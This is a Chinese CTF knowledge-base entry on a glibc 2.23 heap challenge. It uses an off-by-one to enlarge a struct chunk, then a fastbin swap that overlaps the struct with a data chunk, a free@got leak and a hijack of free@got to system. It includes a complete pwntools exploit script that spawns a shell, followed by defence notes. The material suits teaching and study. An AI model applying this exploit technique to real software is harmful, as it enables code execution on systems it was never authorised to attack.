---
id: binary-pwn-heap-offbyone-size-extend-fastbin-struct-data-swap-freegot-system
title: 结构体+数据块双分配菜单堆题：edit 按 size+1 写入改大结构体 chunk，free 后 fastbin 交换使新数据块覆盖新结构体指针指向 free@got，泄露并改 GOT 为 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: offbyone-size-extend-fastbin-struct-data-swap-freegot-system
tags:
- pwn
- heap
- glibc-2.23
- off-by-one
- chunk-extend
- chunk-overlap
- fastbin
- got-hijack
- struct-pointer
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T21:55:22+08:00'
  notes: 已对照原文核对：结构体+数据块双分配、edit size+1 off-by-one 改 0x21->0x41、free 后 0x40/0x20 fastbin 交换、写新数据块覆盖新结构体指针改 free@got、show 泄露后 system 链均与原文 exp 一致；无来源字段，路径 binary/pwn/heap 合法。未验证点：PoC 未在本机复跑，glibc 2.23 为题目环境非受影响版本声明。
url: /docs/binary/pwn/heap/binary-pwn-heap-offbyone-size-extend-fastbin-struct-data-swap-freegot-system/
draft: false
kb_aliases:
- 结构体数据块交换重叠
- fastbin 复用交换 struct 与 data
- 新数据块覆盖新结构体自身
- free@got 改 system
- edit size+1 off-by-one
- 结构体指针指向 GOT 任意读写
---

## 一句话结论

在“每条记录先 malloc 一个 `{size, ptr}` 结构体、再 malloc 数据块”的 glibc 2.23 菜单堆题中，`edit` 按 `stored_size + 1` 读取，多出的 1 字节把下一条记录结构体 chunk 的 size 从 `0x21` 改成 `0x41`；`free` 该记录后，fastbin 里同时有 0x40 的旧结构体和 0x20 的旧数据块，再 `create(0x30)` 时新结构体落到旧数据块、新数据块落到旧结构体，写新数据块即覆盖新结构体自身的 `{size, ptr}`，把 ptr 改成 `free@got`；随后 `show` 从 GOT 泄露 libc、`edit` 把 `free@got` 写成 `system`，`free` 一个内容为 `/bin/sh` 的数据块即 getshell。

## 原理

- **程序结构**：`create(size, content)` 先申请一个 0x20 的结构体 chunk（用户区 `{+0: size, +8: 数据指针}`），再按请求大小申请数据 chunk；`edit(idx)` 用结构体里保存的 size 加 1 作为读取长度；`delete(idx)` 释放数据块和结构体并置空列表指针；`show(idx)` 按结构体的 size 从数据指针打印。
- **off-by-one 的来源**：0x20 chunk 的用户可用区是 0x18 字节，第 0x19 个字节正好落在下一个 chunk 的 size 字段最低字节。对 `create(0x18)` 的数据块 `edit(0, "/bin/sh\x00" + "a"*0x10 + "\x41")`：前 0x18 字节填满用户区（含下一 chunk 的 prev_size 位置），最后 1 字节把紧随其后的结构体 chunk size `0x21` 改成 `0x41`，`PREV_INUSE` 仍为 1，size 合法。
- **fastbin 交换**：`delete(1)` 时被扩大的结构体按 0x40 大小进入 0x40 fastbin，其数据块按 0x20 进入 0x20 fastbin。再 `create(0x30)`：结构体 malloc(0x20) 先从 0x20 fastbin 取走旧数据块，数据 malloc(0x40) 从 0x40 fastbin 取走旧结构体——新结构体的内存是旧数据块，新数据块的内存是旧结构体，两者物理相邻且新数据块（0x40 chunk，用户区 0x30）向后覆盖到新结构体所在 chunk。
- **自覆盖结构体**：新结构体位于旧数据块用户区，新数据块用户区从旧结构体用户区开始；`create` 写入的 0x30 字节在偏移 0x20/0x28 处正好是新结构体的 size 与 ptr 字段。payload `p64(0)*4 + p64(0x30) + p64(free@got)` 把新结构体改成 `{size: 0x30, ptr: free@got}`，于是这条记录获得“以 free@got 为缓冲区、长度 0x30”的任意读写能力。
- **GOT 泄露与劫持**：`show(1)` 从 `free@got` 读出 free 的 libc 地址，算出 libc 基址与 system 地址；`edit(1, p64(system))` 把 `free@got` 覆盖为 system。free@got 可写依赖 Partial RELRO。
- **触发**：0 号记录的数据块内容最初就写成 `/bin/sh\x00`，`delete(0)` 调用 `free(data0)`，此时 free 已被替换为 system，等价于 `system("/bin/sh")`。
- **边界**：链依赖 glibc 2.23（无 tcache，fastbin 直接复用、无 safe-linking）；2.26+ 有 tcache 时同尺寸释放先进 tcache，需要调整；2.32+ safe-linking 与 2.34+ GOT/钩子加固会改变落点。

## 触发条件

- glibc 2.23 一类无 tcache 的环境；Partial RELRO（GOT 可写）。
- `edit` 读取长度为 `stored_size + 1`（或其它单字节越界），能写到下一 chunk 的 size 最低字节。
- 记录采用“结构体 `{size, ptr}` + 独立数据块”双分配，且结构体与数据块在堆上按固定顺序交错。
- 有 `show` 可按结构体的 size/ptr 打印（用于 GOT 泄露）和可反复调用的 `edit`。

## 利用步骤

1. `create(0x18, "/bin/sh\x00")`、`create(0x10, "2222")`，布置两条记录（结构体 chunk 0x20、数据块 chunk 0x20）。
2. `edit(0, "/bin/sh\x00" + "a"*0x10 + "\x41")`：用 0x19 字节把记录 1 结构体的 size 从 0x21 改为 0x41。
3. `delete(1)`：旧结构体进 0x40 fastbin，旧数据块进 0x20 fastbin。
4. `create(0x30, p64(0)*4 + p64(0x30) + p64(free@got))`：新结构体取旧数据块、新数据块取旧结构体，写入时覆盖新结构体自身，得到 `{size 0x30, ptr free@got}`。
5. `show(1)` 读取 `free@got` 的 libc 地址，计算 libc base、system。
6. `edit(1, p64(system))` 把 `free@got` 改为 system。
7. `delete(0)` 释放内容为 `/bin/sh` 的 0 号数据块，触发 `system("/bin/sh")`。

## PoC

```python
from pwn import *
context(log_level='debug', arch='amd64')
p = process('./heapcreator')
elf = ELF('./heapcreator'); libc = ELF('./libc.so.6')

def create(size, content):
    p.sendlineafter(b":", b"1"); p.sendlineafter(b":", str(size).encode()); p.sendlineafter(b":", content)
def edit(idx, content):
    p.sendlineafter(b":", b"2"); p.sendlineafter(b":", str(idx).encode()); p.sendlineafter(b":", content)
def show(idx):
    p.sendlineafter(b":", b"3"); p.sendlineafter(b":", str(idx).encode())
def delete(idx):
    p.sendlineafter(b":", b"4"); p.sendlineafter(b":", str(idx).encode())

free_got = elf.got['free']
create(0x18, b"/bin/sh\x00")            # 0
create(0x10, b"2222")                   # 1
edit(0, b"/bin/sh\x00" + b"a"*0x10 + b"\x41")   # struct1 size 0x21 -> 0x41
delete(1)                               # struct1 -> fastbin 0x40, data1 -> fastbin 0x20
create(0x30, p64(0)*4 + p64(0x30) + p64(free_got))  # 1: 新数据块覆盖新结构体 -> ptr=free@got
show(1)
p.recvuntil(b"Content : ")
free_addr = u64(p.recvuntil(b"Done !").split(b"\n")[0].ljust(8, b"\x00"))
libc_base = free_addr - libc.sym['free']
edit(1, p64(libc_base + libc.sym['system']))        # free@got = system
delete(0)                               # free("/bin/sh") -> system("/bin/sh")
p.interactive()
```

## 变体与关联

- **同族 off-by-one 改 size 造重叠**：[[binary-pwn-heap-glibc223-offbyone-size-extend-overlap-metadata-ptr-freehook]]（元数据指针改 `__free_hook`、unsorted bin 泄露）、[[binary-pwn-heap-offbyone-extend-tcache-full-unsorted-overlap-freehook]]（tcache 填满后进 unsorted）、[[binary-pwn-heap-hacknote-offbyone-strlen-size-overlap-fastbin-malloc-hook-shellcode]]（strlen 重算 size 的变体）。
- **结构体重叠劫持**：[[binary-pwn-heap-hacknote-content-overlaps-struct-funcptr]]（UAF 下新 content 覆盖旧结构体函数指针）、[[binary-pwn-heap-uaf-struct-reuse-data-pointer]]。
- **落点变体**：结构体 ptr 也可指向 `__free_hook`、`__malloc_hook`、其它 GOT 项或 `.fini_array`；泄露也可走 unsorted bin 的 main_arena 指针。tcache 版本可把“改 size + fastbin”换成 tcache extend/poisoning。

## 检测与防御

- **代码审计**：搜索 `read(..., size + 1, ...)` 一类长度计算；用户可用区是 `chunk_size - 0x10`，任何 `+1` 都会落到下一 chunk 的 size 字节。
- **程序侧**：edit 严格按申请大小限长；free 后置零并校验；不要把 `{size, ptr}` 元数据与数据块交错放在可重叠区域，或对指针做完整性校验。
- **加固**：升级 glibc 启用 tcache key/safe-linking、移除 hooks；Full RELRO 使 GOT 只读；PIE + ASLR 提高地址预测难度；开发期用 ASan 捕获单字节越界。
